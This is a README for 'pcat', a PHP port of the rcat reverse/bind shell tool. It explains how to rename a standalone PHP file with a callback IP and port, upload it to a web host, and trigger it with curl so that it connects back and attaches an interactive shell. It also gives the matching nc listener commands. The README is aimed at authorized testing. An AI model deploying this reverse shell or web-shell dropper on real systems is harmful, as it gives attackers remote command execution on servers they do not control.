# pcat (PHP port)

Pure PHP port of the Rust [`rcat`](https://github.com/xct/rcat) reverse/bind shell CLI. It keeps the original command surface and stream behavior as closely as PHP allows.

## Requirements

- PHP 8.1+ (CLI)
- No Composer dependencies
- `bypass_shell` flag is required on Windows to avoid `cmd.exe` quoting issues.

## Installation

Clone or copy this directory and run the script with PHP:

```sh
php pcat.php --help
```

On Unix-like systems you can also execute it directly:

```sh
chmod +x pcat.php
./pcat.php --help
```

## Single-file payload

`pcat-standalone.php` is a self-contained version with no `require`/`include` statements. Copy and
rename it to `pcat_<ip>_<port>.php`, then upload that one file to the authorized lab host. When the
file is requested (for example with `curl`), it connects back to `<ip>:<port>` and attaches a shell.

```sh
cp pcat-standalone.php pcat_192.0.2.10_4444.php
# on the listener host:
nc -lvnp 4444
# on macOS, bind the listener address explicitly:
nc -4 -l 192.0.2.10 4444
# on the authorized web host:
curl http://lab.example/pcat_192.0.2.10_4444.php
```

The filename must be `pcat_<ip>_<port>.php`; a generic `name.php` only prints help.

The HTTP request blocks until the shell exits. `proc_open` must be enabled; the shell runs with the
web server user's privileges. Use only on systems you are authorized to test.

## Usage

```sh
php pcat.php connect <ip> <port>
php pcat.php listen <ip> <port>
```

Examples:

```sh
# Listen for an incoming TCP connection and relay stdin/stdout
php pcat.php listen 127.0.0.1 9000

# Connect to a listener and attach a shell
php pcat.php connect 127.0.0.1 9000
```

### Filename fallback

When invoked with no subcommand, the script inspects its basename (without `.php`). If the name contains `_` and splits into exactly 3 parts, it connects to `parts[1]` and `parts[2]` before the first dot:

```sh
cp pcat.php pcat_127.0.0.1_9000.php
php pcat_127.0.0.1_9000.php
```

If the name does not match that pattern, the top-level `pcat` help is printed.

## CLI behavior

- `-h` / `--help` prints clap-compatible help to stdout and exits `0`.
- `-V` / `--version` prints `pcat 0.1` to stdout and exits `0`.
- `help [subcommand]` prints the requested help to stdout and exits `0`.
- Unknown/missing arguments print a clap-style usage error to stderr and exit `2`.
- Runtime bind/connect/spawn failures print a PHP-style `pcat: ...` error to STDERR and exit `101`.

## Platform compatibility

- **Linux / macOS / other Unix (`PHP_OS_FAMILY !== 'Windows'`)**: `connect` runs `/bin/sh -i` with the TCP socket attached to the child's stdin/stdout/stderr.
- **Windows (`PHP_OS_FAMILY === 'Windows'`)**: `connect` runs `powershell` and relays data between the socket and the child's stdio pipes.

Listen mode uses PHP stream sockets and `stream_select()` on all platforms.

## Security warning

This tool opens a remote shell over TCP. Use it only on systems and networks you are explicitly authorized to test or administer. Do not expose listeners to untrusted networks.

## Known limitations

- Runtime failures print PHP-style `rcat: ...` errors to STDERR and exit code `101`; this is a pure-PHP error format, not Rust panic text.
- Windows stderr is pumped as a separate pipe rather than OS-merged into stdout (PHP `proc_open` has no direct merge redirection).
- The relay uses `stream_select()` multiplexing, not OS threads.
- The filename fallback uses the PHP script basename (with `.php` removed), not the compiled executable name.
- Address handling is naive (`ip:port` string join), matching the original; IPv6 address forms may need bracketed input.
- Stream/socket failures during relay exit with code `0`, matching the original pump behavior.
- Partial writes are retried so binary data is preserved, unlike Rust's literal code which ignores the write byte count.
- Windows runtime execution was not performed in this macOS environment, so pipe+stream_select behavior is unverified there.
